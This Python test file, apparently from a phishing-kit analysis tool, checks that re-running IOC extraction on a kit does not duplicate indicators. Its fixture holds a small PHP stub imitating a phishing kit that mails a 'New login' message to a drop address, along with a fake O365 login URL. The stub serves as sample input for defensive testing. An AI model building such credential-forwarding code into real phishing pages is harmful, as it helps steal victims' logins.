"""Re-analysing a kit must not duplicate its indicators.

``KitService.reanalyze`` (the Reanalyze button, ``darla reanalyze``) and
the stalled-kit recovery task both re-run the whole pipeline on a kit
that already has indicators.  Every step that writes indicators used a
plain insert, so each re-run stacked another full copy on top of the
last one, inflating the Indicators page counts and the dashboard.

``extract_iocs`` is the step that writes most of them: file IOCs, the
network-derived domain and resolved IP, and the kit's source URL.  This
runs it twice on one kit and checks the second run adds nothing.
"""

from __future__ import annotations

import uuid
from collections import Counter
from pathlib import Path

import pytest
from sqlalchemy import create_engine, select
from sqlalchemy.orm import Session
from sqlalchemy.pool import StaticPool

from darla.models import Base
from darla.models.indicator import Indicator, IndicatorType
from darla.models.kit import Kit, KitStatus
from darla.tasks import analysis as analysis_module

KIT_PHP = """<?php
$recipient = "dropbox@acme.test";
$chat = "-1001234567890";
mail($recipient, "New login", $body);
"""


@pytest.fixture()
def engine():
    # One shared in-memory database across the sessions each task run
    # opens (``get_sync_db`` hands out a fresh session per call).
    engine = create_engine(
        "sqlite://",
        connect_args={"check_same_thread": False},
        poolclass=StaticPool,
    )
    Base.metadata.create_all(engine, tables=[Kit.__table__, Indicator.__table__])
    yield engine
    engine.dispose()


@pytest.fixture()
def kit_id(engine) -> uuid.UUID:
    kit = Kit(
        id=uuid.uuid4(),
        source_url="https://login.evil-relay.test/o365/index.php",
        status=KitStatus.ANALYZING,
        chain_depth=0,
    )
    with Session(engine) as db:
        db.add(kit)
        db.commit()
        return kit.id


def _run_extract_iocs(monkeypatch, engine, kit_id: uuid.UUID, extract_dir: Path) -> dict:
    monkeypatch.setattr(analysis_module, "get_sync_db", lambda: Session(engine))
    # Postgres-only upsert; the analysis-result row isn't under test here.
    monkeypatch.setattr(analysis_module, "upsert_analysis_result", lambda db, **kw: None)
    # No real DNS from the test suite: resolve the kit's host to a
    # documentation address so the IP indicator path runs too.
    monkeypatch.setattr("socket.gethostbyname", lambda host: "203.0.113.7")
    return analysis_module.extract_iocs.run(
        {"kit_id": str(kit_id), "extract_dir": str(extract_dir)},
    )


def _indicator_rows(engine, kit_id: uuid.UUID) -> Counter:
    with Session(engine) as db:
        rows = db.execute(
            select(Indicator.type, Indicator.value).where(Indicator.kit_id == kit_id)
        ).all()
    return Counter((t.value if isinstance(t, IndicatorType) else t, v) for t, v in rows)


def test_rerunning_ioc_extraction_does_not_duplicate_indicators(
    monkeypatch, tmp_path, engine, kit_id,
):
    extract_dir = tmp_path / "extracted"
    extract_dir.mkdir()
    (extract_dir / "index.php").write_text(KIT_PHP)

    first = _run_extract_iocs(monkeypatch, engine, kit_id, extract_dir)
    assert first.get("status") != "failed", first
    after_first = _indicator_rows(engine, kit_id)

    # Sanity: the run produced every kind of indicator this step writes.
    kinds = {kind for kind, _ in after_first}
    assert {"email", "domain", "ip_address", "source_url"} <= kinds, after_first

    second = _run_extract_iocs(monkeypatch, engine, kit_id, extract_dir)
    assert second.get("status") != "failed", second
    after_second = _indicator_rows(engine, kit_id)

    assert after_second == after_first
    assert all(n == 1 for n in after_second.values()), after_second
